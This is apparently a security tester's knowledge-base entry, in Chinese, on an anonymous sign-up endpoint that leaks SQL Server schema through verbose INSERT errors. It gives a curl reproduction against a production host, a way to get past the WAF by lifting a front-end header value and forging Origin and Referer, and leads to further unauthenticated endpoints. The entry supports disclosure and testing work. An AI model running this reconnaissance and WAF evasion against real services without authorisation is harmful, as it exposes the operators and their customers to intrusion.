# Cadastro 匿名注册端点回显 SQL Server INSERT 原文（库/表/列结构泄露）

## 结论
`POST /api/v1/Cadastro/usuario` 在无需任何凭据的情况下，把业务层数据库 INSERT 异常原文透传给匿名调用者：

```json
{"input":{},"messages":[
 "Cannot insert the value NULL into column 'Nickname', table 'Platform.dbo.User'; column does not allow nulls. INSERT fails.\nCannot insert the value NULL into column 'UserId', table 'Platform.dbo.User_Role'; column does not allow nulls. INSERT fails.\nThe statement has been terminated.\nThe statement has been terminated."
]}
```

从一句话拿到四件事：
1. 后端是 **Microsoft SQL Server**（错误文案是 MSSQL 的原文）；
2. 库名 **Platform**；
3. 两张表 **dbo.User**、**dbo.User_Role**（说明是用户 + 角色映射的双表写入）；
4. 非空列 **Nickname**、**UserId**。

价值在于精确的库表列结构与 ORM 写入顺序，为后续字段猜测、DTO 逆向、注入点评估省掉大量盲猜；本身不泄露记录数据。

## 前置条件
- host 形如 `<product>.production.api.<org>.systems`，业务前缀 `/api/v1/Cadastro`，443 可达（.NET/ASP.NET Core 独立网关，Akamai 边缘前置）。
- 三个「伪鉴权」头必须齐（全部是前端公开值，不是账号凭据）：
  - `X-Origin-ID`：从前端 bundle（`main-*.js` / chunk）里 grep `X-Origin-ID` 取；
  - `Origin` / `Referer`：指向对应前端站点。缺这些会被 Akamai 按规则打回 403 / ~444B `Access Denied`。
- 一个**真实** `idAssessor`（同主机 `GET /api/v1/Cadastro/assessor` 可匿名取到，见关联条目）。
- `cpf` 用校验位合法的生成值；`email` 用不存在的地址；所有测试值统一 `sec-test` 前缀。
- 本机挂代理/fake-ip 时必须 `curl --noproxy '*'`。
- 无需账号、Cookie、JWT、验证码。

## 复现请求
```bash
HOST=<product>.production.api.<org>.systems
REF=https://<frontend-host>
XID=<从 bundle 提取的 X-Origin-ID>

curl -sS --noproxy '*' -D hdr.txt -o body.json -X POST "https://$HOST/api/v1/Cadastro/usuario" \
  -H 'Content-Type: application/json' \
  -H "X-Origin-ID: $XID" \
  -H "Origin: $REF" -H "Referer: $REF/" \
  -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36' \
  --data '{
    "applicationRoleId": 2,
    "senha": "<任意>",
    "telPrincipalDDD": 11,
    "telPrincipalNumero": 999991234,
    "nome": "SEC TEST",
    "email": "sec-test-a@example.com",
    "cpf": "<校验位合法值>",
    "optIn": false,
    "idAssessor": <真实投顾 id>,
    "origemLogin": "sec-test",
    "userAgent": "Mozilla/5.0 ... sec-test"
  }'

grep -Ei 'HTTP/|content-type|content-length' hdr.txt
python3 -c "import json;print(json.load(open('body.json'))['messages'])"
```

实测回显：`HTTP/2 400`，349 字节，`messages` 为上文那段 MSSQL INSERT 错误。

## 判据
- HTTP 400 且 `messages` 中同时出现：
  - `Cannot insert the value NULL into column '<COL>', table '<DB>.dbo.<TABLE>'`
  - `INSERT fails` / `The statement has been terminated.`
- ⇒ 数据库错误原文直出，判定 schema/错误透传成立。

## 必做对照（区分「DB 透传」和「通用错误页」）
同一 body **删掉 `idAssessor`** 再发一次：
```
HTTP/2 400, 79B
{"input":{},"messages":["Assessor inativo. Para prosseguir, escolha um novo."]}
```
- 业务校验先失败 ⇒ 带 idAssessor 的那一发**确实推进到了 INSERT 阶段**，上一条不是 WAF/框架通用 400。
- 反过来，如果去掉 idAssessor 仍回 SQL 原文，则说明该环境连业务校验都缺，性质要重新评估。

## 常见失败原因
| 现象 | 判断 |
|---|---|
| 403 / ~440~450B `Access Denied` | 缺 Origin/Referer/浏览器 UA，或 `X-Origin-ID` 随前端构建失效（回 bundle 重提）；是 WAF 不是端点消失 |
| 404 | 路径大小写不符（`Cadastro` 首字母大写） |
| 400 但 messages 是西语业务文案 | 输入被业务校验挡在 DB 之前：补/换 `idAssessor`、补必填字段 |
| 200 / 201 并返回 id | 该环境补了必填校验或已修复；**立即停手**，不要用真实 CPF 继续试写 |
| body 是 HTML/代理页 | 没加 `--noproxy '*'`（requests 用 `trust_env=False`） |

## 边界（写报告/定级时必须带上）
- 本条只证明 **错误透传 + schema 泄露**，属 info-leak（本例 low）。
- **未证明**越权写库、**未证明** SQL 注入：这是参数化 INSERT 的参数缺失触发的 ORM/驱动错误，不是拼接注入。
- 端点确实是匿名可达的建号路径；若目标校验宽松理论上可能真落库，但**未证实前不要宣称「可匿名建号」**，除非已拿到 200/201 + 账号 id 并完成登录闭环。
- 全程只用合成的 `sec-test` 数据，不碰真实客户 CPF/邮箱；入库前把任何真实人名脱敏。

## 横向
同主机同前缀还有：
- `/api/v1/Cadastro/assessor` 匿名返回全量投顾目录（正是取真实 `idAssessor` 的地方）；
- `/swagger/v1/swagger.json` 匿名可读 → 先读 DTO，再逐个验证同族端点，比盲猜字段快得多。

## 关联
- 同主机 Cadastro 网关投顾目录越权：`genial-plataforma-cadastro-assessor-unauth-directory-enum`（kb id 1647）。
- 其它「详细报错泄露 SQL/schema」的通用打法可参照：Express+pg 日志收集器错误回显（kb 1386）、Lumen /cotiz/api/public 异常回显（kb 524）。